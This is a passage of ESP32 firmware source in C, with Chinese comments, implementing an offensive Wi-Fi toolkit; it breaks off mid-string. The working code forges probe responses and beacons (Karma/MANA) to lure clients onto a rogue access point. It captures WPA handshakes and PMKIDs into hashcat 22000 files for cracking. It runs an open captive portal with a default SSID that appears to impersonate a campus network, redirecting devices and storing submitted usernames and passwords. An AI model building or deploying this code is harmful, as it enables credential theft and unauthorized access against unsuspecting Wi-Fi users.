/**
 * @file div_wifi.c
 * @brief Wi-Fi toolkit: hidden-SSID revealer, Karma, captive portal, packet monitor.
 *
 * Shares the radio with div_atk (same exclusive toolkit ownership).
 */
#include "div_wifi.h"

#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <sys/stat.h>
#include <sys/time.h>

#include "esp_heap_caps.h"
#include "esp_http_server.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "lwip/inet.h"
#include "lwip/sockets.h"
#include "nvs.h"
#include "nvs_flash.h"

#include "div_atk.h"
#include "div_store.h"

static const char *TAG = "DIV_WIFI";

#define CH_MIN 1
#define CH_MAX 13
#define MAX_REVEAL 8
#define MAX_KARMA 8
/* KARMA 信标速率：8 个诱饵分 200 pps，每个 ~25 Hz，
 * 客户端跳信道时每个信道停留期内一定能看到。 */
#define KARMA_BEACON_PPS 200
#define PCAP_FRAMES 192
#define PCAP_SNAPLEN 128

/* 门户提交：环形缓存最近几笔，供设备端直接显示 */
#define PORTAL_HITS_MAX  8
#define PORTAL_FIELD_MAX 40

typedef struct {
    char user[PORTAL_FIELD_MAX];
    char pass[PORTAL_FIELD_MAX];
} portal_hit_t;

/* ───────────────────────── shared state ───────────────────────── */

static struct {
    bool inited;

    /* hidden SSID */
    bool hidden_run;
    uint8_t hidden_bssid[6];
    uint8_t hidden_ch;
    volatile uint32_t hidden_deauths;
    div_hidden_t revealed[MAX_REVEAL];
    volatile int revealed_n;

    /* karma */
    bool karma_run;
    volatile uint32_t karma_probes;
    char karma_ssid[MAX_KARMA][33];
    volatile int karma_ssid_n;
    uint32_t karma_last_pub;
    int karma_pub_n;            /* 上次发布时用了几个 SSID，避免反复重启发射任务 */

    /* portal */
    bool portal_run;
    volatile uint32_t portal_hits;      /* 所有 HTTP 请求（含探测） */
    volatile uint32_t portal_submits;   /* 真正提交表单的次数 */
    portal_hit_t hit[PORTAL_HITS_MAX];
    void *http;
    TaskHandle_t dns_task;

    /* monitor */
    bool mon_run;
    volatile uint32_t mgmt, ctrl, data;
    volatile uint32_t beacon, probe_req, deauth, assoc;
    volatile uint8_t mon_ch;
    uint32_t mon_last_hop;

    /* pcap ring */
    uint16_t pcap_len[PCAP_FRAMES];
    uint32_t pcap_ts[PCAP_FRAMES];   /* 抓到的时刻，微秒（相对开机） */
    uint8_t pcap_rssi[PCAP_FRAMES];
    uint8_t pcap_ch[PCAP_FRAMES];
    uint8_t *pcap_buf;          /* PCAP_FRAMES * PCAP_SNAPLEN, PSRAM */
    volatile int pcap_n;
    volatile uint32_t pcap_total;
} S;

/* ───────────────────────── helpers ───────────────────────── */

static void promiscuous_set(bool on);

static void hop_channel(uint32_t interval_ms)
{
    uint32_t now = (uint32_t)(esp_timer_get_time() / 1000);
    if (now - S.mon_last_hop < interval_ms) return;
    S.mon_last_hop = now;
    uint8_t ch = S.mon_ch;
    ch = (ch >= CH_MAX) ? CH_MIN : (uint8_t)(ch + 1);
    S.mon_ch = ch;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

/* SSID IE = tag 0. Returns length or -1. */
static int parse_ssid_ie(const uint8_t *ies, int len, char *out, size_t out_sz)
{
    int i = 0;
    while (i + 2 <= len) {
        uint8_t tag = ies[i];
        uint8_t tlen = ies[i + 1];
        if (i + 2 + tlen > len) break;
        if (tag == 0 && tlen > 0) {
            size_t n = tlen < out_sz - 1 ? tlen : out_sz - 1;
            memcpy(out, ies + i + 2, n);
            out[n] = '\0';
            return (int)n;
        }
        i += 2 + tlen;
    }
    return -1;
}

static void remember_revealed(const char *ssid, const uint8_t *bssid, uint8_t ch)
{
    if (ssid == NULL || ssid[0] == '\0') return;

    int n = S.revealed_n;
    for (int i = 0; i < n; i++) {
        if (strcmp(S.revealed[i].ssid, ssid) == 0) return;
    }
    if (n >= MAX_REVEAL) return;

    size_t sl = strlen(ssid);
    if (sl > sizeof(S.revealed[n].ssid) - 1) sl = sizeof(S.revealed[n].ssid) - 1;
    memcpy(S.revealed[n].ssid, ssid, sl);
    S.revealed[n].ssid[sl] = '\0';
    memcpy(S.revealed[n].bssid, bssid, 6);
    S.revealed[n].channel = ch;
    S.revealed_n = n + 1;

    ESP_LOGW(TAG, "SSID revealed: %s (ch%u)", ssid, (unsigned)ch);
}

static void remember_probe(const char *ssid)
{
    if (ssid == NULL || ssid[0] == '\0') return;
    int n = S.karma_ssid_n;
    for (int i = 0; i < n; i++) {
        if (strcmp(S.karma_ssid[i], ssid) == 0) return;
    }
    if (n >= MAX_KARMA) return;
    size_t sl = strlen(ssid);
    if (sl > sizeof(S.karma_ssid[n]) - 1) sl = sizeof(S.karma_ssid[n]) - 1;
    memcpy(S.karma_ssid[n], ssid, sl);
    S.karma_ssid[n][sl] = '\0';
    S.karma_ssid_n = n + 1;
    ESP_LOGI(TAG, "probe: %s", ssid);
}

/* ═════════════ MANa：主动应答探测请求 ═════════════
 *
 * probe response(0x050) 在 IDF 5.5 白名单内。收到探测请求后立刻以同名 SSID
 * 回一个探测响应，客户端会认为"这个 AP 就在旁边"，从而主动关联上来。
 * 这是被动 KARMA（只听不回）的升级版，业界叫 MANA。
 */
typedef struct {
    uint8_t dst[6];
    char    ssid[33];
    uint8_t ch;
} mana_req_t;

static QueueHandle_t s_mana_q;
static volatile bool s_mana_run;
static volatile uint32_t s_mana_sent;
static uint8_t s_mana_bssid[6];

static int build_probe_resp(uint8_t *b, const char *ssid, const uint8_t *dst, uint8_t ch)
{
    uint8_t *p = b;
    size_t slen = strlen(ssid);
    if (slen > 32) slen = 32;

    *p++ = 0x50; *p++ = 0x00;              /* management / probe response */
    *p++ = 0x00; *p++ = 0x00;
    memcpy(p, dst, 6); p += 6;             /* DA = 请求的客户端 */
    memcpy(p, s_mana_bssid, 6); p += 6;    /* SA */
    memcpy(p, s_mana_bssid, 6); p += 6;    /* BSSID */
    *p++ = 0x00; *p++ = 0x00;

    memset(p, 0x00, 8); p += 8;            /* timestamp */
    *p++ = 0x64; *p++ = 0x00;              /* beacon interval 100 TU */
    *p++ = 0x21; *p++ = 0x04;              /* capability: ESS */

    *p++ = 0x00; *p++ = (uint8_t)slen;     /* SSID IE */
    memcpy(p, ssid, slen); p += slen;

    *p++ = 0x01; *p++ = 0x08;              /* supported rates */
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8b; *p++ = 0x96;
    *p++ = 0x24; *p++ = 0x30; *p++ = 0x48; *p++ = 0x6c;

    *p++ = 0x03; *p++ = 0x01; *p++ = ch ? ch : 6;   /* DS parameter */
    return (int)(p - b);
}

static void mana_task(void *arg)
{
    (void)arg;
    mana_req_t r;
    uint8_t frame[160];

    while (s_mana_run) {
        if (xQueueReceive(s_mana_q, &r, pdMS_TO_TICKS(200)) != pdTRUE) continue;
        int n = build_probe_resp(frame, r.ssid, r.dst, r.ch);
        if (esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false) == ESP_OK) {
            s_mana_sent++;
        }
    }
    vTaskDelete(NULL);
}

bool div_mana_start(void)
{
    if (s_mana_run) return true;
    if (s_mana_q == NULL) {
        s_mana_q = xQueueCreate(16, sizeof(mana_req_t));
        if (s_mana_q == NULL) return false;
    }
    esp_wifi_get_mac(WIFI_IF_AP, s_mana_bssid);
    s_mana_sent = 0;
    s_mana_run = true;
    if (xTaskCreate(mana_task, "mana", 4096, NULL, 6, NULL) != pdPASS) {
        s_mana_run = false;
        return false;
    }
    ESP_LOGW(TAG, "MANA active responder started");
    return true;
}

void div_mana_stop(void) { s_mana_run = false; }
bool div_mana_running(void) { return s_mana_run; }
uint32_t div_mana_sent(void) { return s_mana_sent; }

/* ═════════════ WPA 握手 / PMKID 抓取 ═════════════
 *
 * 纯被动：只嗅探 EAPOL-Key 帧，不发任何帧，所以完全不受白名单限制。
 * M1 里能提到 PMKID，M2 里能提到 MIC + SNonce，组合后导出 hashcat 22000。
 */
#define CRACK_MAX       10
#define CRACK_EAPOL_MAX 256
#define SSID_CACHE_MAX  24

typedef struct {
    bool    used;
    uint8_t bssid[6], sta[6];
    char    ssid[33];
    uint8_t pmkid[16];  bool have_pmkid;
    uint8_t mic[16];    bool have_mic;
    uint8_t snonce[32];
    uint8_t anonce[32];
    uint8_t eapol[CRACK_EAPOL_MAX];
    int     eapol_len;
} crack_ent_t;

typedef struct { uint8_t bssid[6]; char ssid[33]; } ssid_cache_t;

static crack_ent_t  s_crack[CRACK_MAX];
static ssid_cache_t s_ssid_cache[SSID_CACHE_MAX];
static volatile bool s_crack_run;
static int s_crack_pmkid_n, s_crack_hs_n;

static void ssid_cache_put(const uint8_t *bssid, const char *ssid)
{
    if (ssid == NULL || ssid[0] == '\0') return;
    for (int i = 0; i < SSID_CACHE_MAX; i++) {
        if (s_ssid_cache[i].bssid[0] == 0) continue;
        if (memcmp(s_ssid_cache[i].bssid, bssid, 6) == 0) {
            size_t n1 = strlen(ssid); if (n1 > 32) n1 = 32;
            memcpy(s_ssid_cache[i].ssid, ssid, n1);
            s_ssid_cache[i].ssid[n1] = 0;
            return;
        }
    }
    for (int i = 0; i < SSID_CACHE_MAX; i++) {
        if (s_ssid_cache[i].bssid[0] == 0) {
            memcpy(s_ssid_cache[i].bssid, bssid, 6);
            memset(s_ssid_cache[i].ssid, 0, sizeof(s_ssid_cache[i].ssid));
            size_t n1 = strlen(ssid); if (n1 > 32) n1 = 32;
            memcpy(s_ssid_cache[i].ssid, ssid, n1);
            s_ssid_cache[i].ssid[n1] = 0;
            return;
        }
    }
}

static const char *ssid_cache_get(const uint8_t *bssid)
{
    for (int i = 0; i < SSID_CACHE_MAX; i++) {
        if (s_ssid_cache[i].bssid[0] == 0) continue;
        if (memcmp(s_ssid_cache[i].bssid, bssid, 6) == 0) return s_ssid_cache[i].ssid;
    }
    return NULL;
}

static crack_ent_t *crack_find(const uint8_t *ap, const uint8_t *sta, bool create)
{
    crack_ent_t *free_slot = NULL;
    for (int i = 0; i < CRACK_MAX; i++) {
        if (!s_crack[i].used) {
            if (free_slot == NULL) free_slot = &s_crack[i];
            continue;
        }
        if (memcmp(s_crack[i].bssid, ap, 6) == 0 &&
            memcmp(s_crack[i].sta, sta, 6) == 0) {
            return &s_crack[i];
        }
    }
    if (!create || free_slot == NULL) return NULL;
    memset(free_slot, 0, sizeof(*free_slot));
    free_slot->used = true;
    memcpy(free_slot->bssid, ap, 6);
    memcpy(free_slot->sta, sta, 6);
    return free_slot;
}

static void crack_eapol(const uint8_t *f, int len)
{
    if (!s_crack_run) return;

    int hl = ((f[0] & 0x80) != 0) ? 26 : 24;      /* QoS 多 2 字节 */
    if (len < hl + 8 + 99) return;

    const uint8_t *llc = f + hl;
    if (!(llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03 &&
          llc[6] == 0x88 && llc[7] == 0x8E)) return;

    const uint8_t *e = llc + 8;
    int elen = len - hl - 8;
    if (e[1] != 0x03 || e[4] != 0x02) return;     /* EAPOL-Key / RSN */

    uint16_t ki = (uint16_t)(e[5] | (e[6] << 8));
    bool ack = (ki & 0x0008) != 0;
    bool mic = (ki & 0x0100) != 0;

    uint8_t fromds = (f[1] & 0x02) != 0;
    const uint8_t *ap  = fromds ? (f + 10) : (f + 4);
    const uint8_t *sta = fromds ? (f + 4)  : (f + 10);

    crack_ent_t *ent = crack_find(ap, sta, true);
    if (ent == NULL) return;

    const char *nm = ssid_cache_get(ap);
    if (nm && nm[0]) {
        size_t nl = strlen(nm); if (nl > 32) nl = 32;
        memcpy(ent->ssid, nm, nl); ent->ssid[nl] = 0;
    }

    if (ack && !mic) {
        memcpy(ent->anonce, e + 17, 32);
        int kd_len = (int)(e[97] | (e[98] << 8));
        const uint8_t *kd = e + 99;
        if (kd_len > 0 && elen >= 99 + kd_len) {
            for (int i = 0; i + 22 <= kd_len; i++) {
                if (kd[i] == 0xDD && kd[i + 1] == 0x14 && kd[i + 2] == 0x00 &&
                    kd[i + 3] == 0x0F && kd[i + 4] == 0xAC && kd[i + 5] == 0x04) {
                    memcpy(ent->pmkid, kd + i + 6, 16);
                    if (!ent->have_pmkid) { s_crack_pmkid_n++; }
                    ent->have_pmkid = true;
                    break;
                }
            }
        }
    } else if (!ack && mic) {
        memcpy(ent->snonce, e + 17, 32);
        memcpy(ent->mic, e + 81, 16);
        int n = elen > CRACK_EAPOL_MAX ? CRACK_EAPOL_MAX : elen;
        memcpy(ent->eapol, e, n);
        ent->eapol_len = n;
        if (!ent->have_mic) { s_crack_hs_n++; }
        ent->have_mic = true;
    }
}

void div_crack_start(void)
{
    if (!div_wifi_init()) return;
    div_atk_stop_all();

    memset(s_crack, 0, sizeof(s_crack));
    s_crack_pmkid_n = 0;
    s_crack_hs_n = 0;
    s_crack_run = true;

    /* 原来这里只把标志位置真就完事 —— 既不开混杂模式也不设信道，
     * 而 wifi_sniff() 根本不会被调用，等于按下 START 什么都不会收到。
     * 混杂模式只有 monitor / hidden / karma 三个入口会打开。 */
    promiscuous_set(true);

    /* 四次握手只可能出现在 AP 所在信道，跳频反而降低命中率，所以锁一个信道。
     * 没有更好信息时停在 6（2.4G 最拥挤的那条）。 */
    S.mon_ch = 6;
    esp_wifi_set_channel(S.mon_ch, WIFI_SECOND_CHAN_NONE);

    ESP_LOGW(TAG, "WPA capture started (passive)");
}

void div_crack_stop(void)
{
    if (!s_crack_run) return;
    s_crack_run = false;
    /* 别的监听者还开着就别关混杂模式 */
    if (!S.mon_run && !S.hidden_run && !S.karma_run) promiscuous_set(false);
    ESP_LOGW(TAG, "WPA capture stopped: pmkid=%d hs=%d", s_crack_pmkid_n, s_crack_hs_n);
}
bool div_crack_running(void) { return s_crack_run; }
int div_crack_pmkid_count(void) { return s_crack_pmkid_n; }
int div_crack_hs_count(void) { return s_crack_hs_n; }

static void hexcat(char *out, size_t out_len, const uint8_t *in, int n)
{
    static const char h[] = "0123456789abcdef";
    size_t o = strlen(out);
    for (int i = 0; i < n && o + 2 < out_len; i++) {
        out[o++] = h[in[i] >> 4];
        out[o++] = h[in[i] & 0x0f];
    }
    out[o] = '\0';
}

bool div_crack_save(char *path, size_t path_len)
{
    if (!div_store_init()) return false;

    static int seq;
    snprintf(path, path_len, DIV_STORE_ROOT "/captures/wpa_%04d.22000", ++seq);

    void *fh = div_store_open(path, "wb");
    if (fh == NULL) return false;

    char line[900];
    bool wrote = false;

    for (int i = 0; i < CRACK_MAX; i++) {
        crack_ent_t *e = &s_crack[i];
        if (!e->used) continue;
        if (!e->have_pmkid && !e->have_mic) continue;

        const char *ssid = e->ssid[0] ? e->ssid : "";

        if (e->have_pmkid) {
            snprintf(line, sizeof(line), "WPA*01*");
            hexcat(line, sizeof(line), e->pmkid, 16);
            snprintf(line + strlen(line), sizeof(line) - strlen(line),
                     "*%02x%02x%02x%02x%02x%02x*%02x%02x%02x%02x%02x%02x*",
                     e->bssid[0], e->bssid[1], e->bssid[2], e->bssid[3], e->bssid[4], e->bssid[5],
                     e->sta[0], e->sta[1], e->sta[2], e->sta[3], e->sta[4], e->sta[5]);
            strncat(line, ssid, sizeof(line) - strlen(line) - 1);
            strncat(line, "***\n", sizeof(line) - strlen(line) - 1);
            if (!div_store_put(fh, line, strlen(line))) { div_store_close(fh); return false; }
            wrote = true;
        }

        if (e->have_mic && e->eapol_len > 0) {
            snprintf(line, sizeof(line), "WPA*02*");
            hexcat(line, sizeof(line), e->mic, 16);
            snprintf(line + strlen(line), sizeof(line) - strlen(line),
                     "*%02x%02x%02x%02x%02x%02x*%02x%02x%02x%02x%02x%02x*",
                     e->bssid[0], e->bssid[1], e->bssid[2], e->bssid[3], e->bssid[4], e->bssid[5],
                     e->sta[0], e->sta[1], e->sta[2], e->sta[3], e->sta[4], e->sta[5]);
            strncat(line, ssid, sizeof(line) - strlen(line) - 1);
            strncat(line, "*", sizeof(line) - strlen(line) - 1);
            hexcat(line, sizeof(line), e->anonce, 32);
            strncat(line, "*", sizeof(line) - strlen(line) - 1);
            hexcat(line, sizeof(line), e->eapol, e->eapol_len);
            strncat(line, "*00\n", sizeof(line) - strlen(line) - 1);
            if (!div_store_put(fh, line, strlen(line))) { div_store_close(fh); return false; }
            wrote = true;
        }
    }

    div_store_close(fh);
    if (!wrote) {
        remove(path);
        return false;
    }
    ESP_LOGW(TAG, "wpa saved: pmkid=%d hs=%d", s_crack_pmkid_n, s_crack_hs_n);
    return true;
}

/* ───────────────────────── promiscuous callback ───────────────────────── */

static void wifi_sniff(void *buf, wifi_promiscuous_pkt_type_t type)
{
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;

    uint8_t fc0 = f[0];
    uint8_t ftype = (fc0 >> 2) & 0x03;
    uint8_t subtype = (fc0 >> 4) & 0x0f;

    if (ftype == 0) {
        S.mgmt++;
        if (subtype == 8) S.beacon++;
        else if (subtype == 4) S.probe_req++;
        else if (subtype == 12 || subtype == 10) S.deauth++;
        else if (subtype == 0 || subtype == 2) S.assoc++;
    } else if (ftype == 1) {
        S.ctrl++;
    } else if (ftype == 2) {
        S.data++;
    }

    /* hidden SSID：关联帧 / 探测响应 —— 这两种帧都会**明文**带出 SSID，
     * 而且来源 BSSID 就是目标 AP，名字归属没有歧义。
     *
     *   关联请求 (1)  : 客户端重连时带。少见，但不依赖任何前提。
     *   关联响应 (2)  : 同上。
     *   探测响应 (5)  : **主路径**。客户端用定向探测问"XXX 在吗"，
     *                   隐藏 AP 名字匹配就必须应答，应答里的 SSID IE 是明文的。
     *                   客户端随时在探测，所以这条命中率最高。
     *
     * 注意这三个子类型的固定字段长度不一样，SSID IE 的偏移也不同：
     *   assoc req  24 + cap(2) + listen(2)                = 28
     *   assoc resp 24 + cap(2) + status(2) + aid(2)       = 30
     *   probe resp 24 + timestamp(8) + interval(2) + cap(2) = 36
     * 原来 assoc resp 和 probe resp 都按 28 去解析，读到的是错位的字节。 */
    if (S.hidden_run && ftype == 0 &&
        (subtype == 0 || subtype == 2 || subtype == 5)) {
        const uint8_t *bssid = f + 16;
        int hdr = (subtype == 0) ? 28 : (subtype == 2) ? 30 : 36;

        if (memcmp(bssid, S.hidden_bssid, 6) == 0 && len > hdr) {
            char ssid[33];
            if (parse_ssid_ie(f + hdr, len - hdr, ssid, sizeof(ssid)) > 0) {
                remember_revealed(ssid, bssid, S.hidden_ch);
            }
        }
    }

    /* karma / MANA: probe requests carry the SSID the client is looking for */
    if (ftype == 0 && subtype == 4 && len > 24 && (S.karma_run || s_mana_run)) {
        if (S.karma_run) S.karma_probes++;
        char ssid[33];
        int sl = parse_ssid_ie(f + 24, len - 24, ssid, sizeof(ssid));
        if (sl > 0) {
            if (S.karma_run) remember_probe(ssid);
            /* MANA：主动回一个同名探测响应，让客户端主动连上来 */
            if (s_mana_run && s_mana_q != NULL && (f[10] & 0x01) == 0) {
                mana_req_t r;
                memcpy(r.dst, f + 10, 6);      /* SA = 请求的客户端 */
                memset(r.ssid, 0, sizeof(r.ssid));
                memcpy(r.ssid, ssid, (size_t)(sl > 32 ? 32 : sl));
                r.ch = S.mon_ch ? S.mon_ch : 6;
                xQueueSend(s_mana_q, &r, 0);   /* 满了就丢，不阻塞回调 */
            }
        }
    }

    /* 信标 / 探测响应：缓存 BSSID -> SSID，供握手导出时填 ESSID */
    if (ftype == 0 && (subtype == 8 || subtype == 5) && len > 36) {
        char ssid[33];
        if (parse_ssid_ie(f + 36, len - 36, ssid, sizeof(ssid)) > 0) {
            ssid_cache_put(f + 16, ssid);
        }
    }

    /* WPA 握手 / PMKID：只解析 EAPOL，不发帧 */
    if (s_crack_run && ftype == 2) {
        crack_eapol(f, len);
    }

    /* packet monitor: keep a bounded ring for PCAP export */
    if (S.mon_run && S.pcap_buf != NULL) {
        /* ESP-IDF 的 sig_len 含末尾 4 字节 FCS。原样写进 pcap 的话，
         * Wireshark 会把它们当成多余数据，部分解析器直接报 malformed。 */
        int flen = len - 4;
        if (flen < 24) flen = len;
        if (flen > PCAP_SNAPLEN) flen = PCAP_SNAPLEN;

        int slot = S.pcap_n;
        memcpy(S.pcap_buf + (size_t)slot * PCAP_SNAPLEN, f, (size_t)flen);
        S.pcap_len[slot] = (uint16_t)flen;
        S.pcap_ts[slot] = (uint32_t)esp_timer_get_time();
        S.pcap_rssi[slot] = (uint8_t)(int8_t)pkt->rx_ctrl.rssi;
        S.pcap_ch[slot] = S.mon_ch;
        S.pcap_n = (slot + 1) % PCAP_FRAMES;
        S.pcap_total++;
    }
}

static void promiscuous_set(bool on)
{
    if (on) {
        wifi_promiscuous_filter_t filt = {
            .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_CTRL |
                           WIFI_PROMIS_FILTER_MASK_DATA,
        };
        esp_wifi_set_promiscuous_filter(&filt);
        esp_wifi_set_promiscuous_rx_cb(wifi_sniff);
        esp_wifi_set_promiscuous(true);
    } else {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(NULL);
    }
}

/* ───────────────────────── init ───────────────────────── */

bool div_wifi_init(void)
{
    if (S.inited) return true;
    if (!div_atk_init()) return false;
    if (S.pcap_buf == NULL) {
        S.pcap_buf = heap_caps_malloc(PCAP_FRAMES * PCAP_SNAPLEN, MALLOC_CAP_SPIRAM);
        if (S.pcap_buf == NULL) {
            S.pcap_buf = malloc(PCAP_FRAMES * PCAP_SNAPLEN);
        }
    }
    S.mon_ch = 6;
    S.inited = true;
    return true;
}

/* ───────────────────────── hidden SSID ───────────────────────── */

bool div_hidden_start(void)
{
    if (!div_wifi_init()) return false;
    div_atk_stop_all();

    div_ap_t aps[DIV_ATK_MAX_AP];
    int n = div_atk_scan_aps(aps, DIV_ATK_MAX_AP);

    int best = -1;
    for (int i = 0; i < n; i++) {
        bool hidden = (aps[i].ssid[0] == '\0');
        if (!hidden) continue;
        if (best < 0 || aps[i].rssi > aps[best].rssi) best = i;
    }
    if (best < 0) {
        ESP_LOGW(TAG, "no hidden AP found");
        return false;
    }

    memcpy(S.hidden_bssid, aps[best].bssid, 6);
    S.hidden_ch = aps[best].channel;
    S.hidden_deauths = 0;
    S.revealed_n = 0;
    S.hidden_run = true;

    promiscuous_set(true);
    esp_wifi_set_channel(S.hidden_ch, WIFI_SECOND_CHAN_NONE);

    /* ESP-IDF 5.5 的 esp_wifi_80211_tx() 不允许发 deauth(0x0c0)，
     * 没法主动把客户端踢下线。改用"克隆信标"：用目标 BSSID 广播空 SSID
     * 的信标（隐藏 AP 本来就是这么发的），诱使客户端重新关联，
     * 关联请求帧里就会带出真实 SSID。同时被动等待自然重连。 */
    div_atk_set_channel(S.hidden_ch);
    if (!div_atk_clone_start(S.hidden_bssid, "", 40)) {
        ESP_LOGW(TAG, "clone beacon failed, keep passive sniff only");
    }
    ESP_LOGW(TAG, "revealing hidden AP on ch%u", (unsigned)S.hidden_ch);
    return true;
}

void div_hidden_stop(void)
{
    if (!S.hidden_run) return;
    S.hidden_run = false;
    div_atk_stop_all();
    promiscuous_set(false);
}

bool div_hidden_running(void) { return S.hidden_run; }

int div_hidden_results(div_hidden_t *out, int max)
{
    int n = S.revealed_n;
    if (n > max) n = max;
    for (int i = 0; i < n; i++) out[i] = S.revealed[i];
    return n;
}

uint32_t div_hidden_deauths(void)
{
    uint32_t ok = 0;
    div_atk_stats(&ok, NULL, NULL);
    return ok;
}

/* ───────────────────────── Karma ───────────────────────── */

static void karma_publish(void)
{
    int n = S.karma_ssid_n;
    if (n <= 0) return;

    /* 名单没变就别重发。每次 div_atk_beacon_start() 都会先 stop_all() 再建任务，
     * 每 1.5 秒来一次纯属自己抖自己（顺带把 tx 计数清零）。 */
    if (n == S.karma_pub_n && div_atk_running()) return;

    const char *list[MAX_KARMA];
    int m = 0;
    for (int i = 0; i < n && m < MAX_KARMA; i++) {
        if (S.karma_ssid[i][0]) list[m++] = S.karma_ssid[i];
    }
    if (m > 0) {
        div_atk_beacon_start(list, m, KARMA_BEACON_PPS);
        S.karma_pub_n = n;
    }
}

bool div_karma_start(void)
{
    if (!div_wifi_init()) return false;
    div_atk_stop_all();

    S.karma_probes = 0;
    S.karma_ssid_n = 0;
    S.karma_pub_n = 0;
    memset(S.karma_ssid, 0, sizeof(S.karma_ssid));
    S.karma_run = true;
    S.karma_last_pub = 0;

    promiscuous_set(true);
    esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);
    ESP_LOGW(TAG, "karma listening");
    return true;
}

void div_karma_stop(void)
{
    if (!S.karma_run) return;
    S.karma_run = false;
    S.karma_pub_n = 0;
    div_atk_stop_all();
    promiscuous_set(false);
}

bool div_karma_running(void) { return S.karma_run; }

int div_karma_ssids(char out[][33], int max)
{
    int n = S.karma_ssid_n;
    if (n > max) n = max;
    for (int i = 0; i < n; i++) memcpy(out[i], S.karma_ssid[i], 33);
    return n;
}

uint32_t div_karma_probes(void) { return S.karma_probes; }

/** Called from the toolbox refresh timer: rotate harvested SSIDs into beacons. */
void div_karma_tick(void)
{
    if (!S.karma_run) return;
    uint32_t now = (uint32_t)(esp_timer_get_time() / 1000);
    if (now - S.karma_last_pub < 1500) return;
    S.karma_last_pub = now;
    karma_publish();

    /* 信标任务自己在跳信道（beacon 模式 400ms 一轮）。它跑起来之后再从这里跳，
     * 会变成两个跳频器互相抢，实际间隔完全不可预测。
     * 所以只有还没开始发射信标时，才由这里负责扫信道找客户端。 */
    if (!div_atk_running()) {
        hop_channel(400);
    }
}

/* ───────────────────────── captive portal ───────────────────────── */

/* ── AP 名称：存 NVS，可以在设备上直接改，不用改代码重烧 ── */
#define PORTAL_NVS_NS   "portal"
#define PORTAL_SSID_KEY "ssid"
#define PORTAL_SSID_DEF "NJUPT-cmcc"
#define PORTAL_SSID_MAX 32

static char s_ssid[PORTAL_SSID_MAX + 1];
static bool s_ssid_loaded;

const char *div_portal_ssid(void)
{
    if (s_ssid_loaded) return s_ssid;

    s_ssid_loaded = true;
    snprintf(s_ssid, sizeof(s_ssid), "%s", PORTAL_SSID_DEF);

    nvs_handle_t h;
    if (nvs_open(PORTAL_NVS_NS, NVS_READONLY, &h) == ESP_OK) {
        size_t len = sizeof(s_ssid);
        if (nvs_get_str(h, PORTAL_SSID_KEY, s_ssid, &len) != ESP_OK || s_ssid[0] == '\0') {
            snprintf(s_ssid, sizeof(s_ssid), "%s", PORTAL_SSID_DEF);
        }
        nvs_close(h);
    }
    return s_ssid;
}

bool div_portal_set_ssid(const char *ssid)
{
    if (ssid == NULL) return false;
    size_t n = strlen(ssid);
    if (n == 0 || n > PORTAL_SSID_MAX) return false;

    nvs_handle_t h;
    if (nvs_open(PORTAL_NVS_NS, NVS_READWRITE, &h) != ESP_OK) {
        ESP_LOGE(TAG, "nvs open failed");
        return false;
    }
    esp_err_t err = nvs_set_str(h, PORTAL_SSID_KEY, ssid);
    if (err == ESP_OK) err = nvs_commit(h);
    nvs_close(h);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "nvs save ssid: %s", esp_err_to_name(err));
        return false;
    }

    memset(s_ssid, 0, sizeof(s_ssid));
    memcpy(s_ssid, ssid, n);
    s_ssid_loaded = true;

    /* 门户正开着就当场改名，省得 STOP/START 一趟 */
    if (S.portal_run) {
        wifi_config_t c = {0};
        size_t sl = strlen(s_ssid);
        if (sl > sizeof(c.ap.ssid)) sl = sizeof(c.ap.ssid);
        memcpy(c.ap.ssid, s_ssid, sl);
        c.ap.ssid_len = (uint8_t)sl;
        c.ap.channel = 6;
        c.ap.max_connection = 4;
        c.ap.authmode = WIFI_AUTH_OPEN;
        if (esp_wifi_set_config(WIFI_IF_AP, &c) == ESP_OK) {
            ESP_LOGW(TAG, "AP renamed to '%s'", s_ssid);
        }
    }
    return true;
}

/* 门户首页：构建期由 main/CMakeLists.txt 的 EMBED_FILES 打进 .rodata。
 * 改页面只改 main/portal_index.html，重新 idf.py build 就行，不用碰 C 代码。
 * 没有任何外部资源（字体/图片/CDN），断网环境里也能完整渲染。 */
extern const uint8_t portal_index_html_start[] asm("_binary_portal_index_html_start");
extern const uint8_t portal_index_html_end[]   asm("_binary_portal_index_html_end");

static esp_err_t portal_send_page(httpd_req_t *req)
{
    S.portal_hits++;
    httpd_resp_set_type(req, "text/html; charset=utf-8");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store, no-cache, must-revalidate");
    httpd_resp_set_hdr(req, "Pragma", "no-cache");
    return httpd_resp_send(req,
                           (const char *)portal_index_html_start,
                           (ssize_t)(portal_index_html_end - portal_index_html_start));
}

static esp_err_t portal_get(httpd_req_t *req) { return portal_send_page(req); }

/* 各系统的"是否有网络"探测请求。返回 302 指向门户首页，
 * 系统才会判定"被劫持、需要登录"并自动弹窗。 */
static esp_err_t portal_probe(httpd_req_t *req)
{
    S.portal_hits++;
    httpd_resp_set_status(req, "302 Found");
    httpd_resp_set_hdr(req, "Location", "http://192.168.4.1/");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    return httpd_resp_send(req, NULL, 0);
}

/* 认证成功后返回给浏览器的页面。保持与首页同一套配色，
 * 系统浏览器（iOS CNA / Android）看到 200 + 正常页面才会认为“已联网”。 */
static const char PORTAL_OK_HTML[] =
    "<!DOCTYPE html><html lang=zh-CN><head><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>认证成功</title><style>"
    "body{margin:0;min-height:100vh;display:flex;align-items:center;"
    "justify-content:center;background:#edf7ff;font-family:'PingFang SC',"
    "'Microsoft YaHei',sans-serif;color:#22314a;padding:20px}"
    ".box{background:#fff;border-radius:10px;padding:32px 28px;text-align:center;"
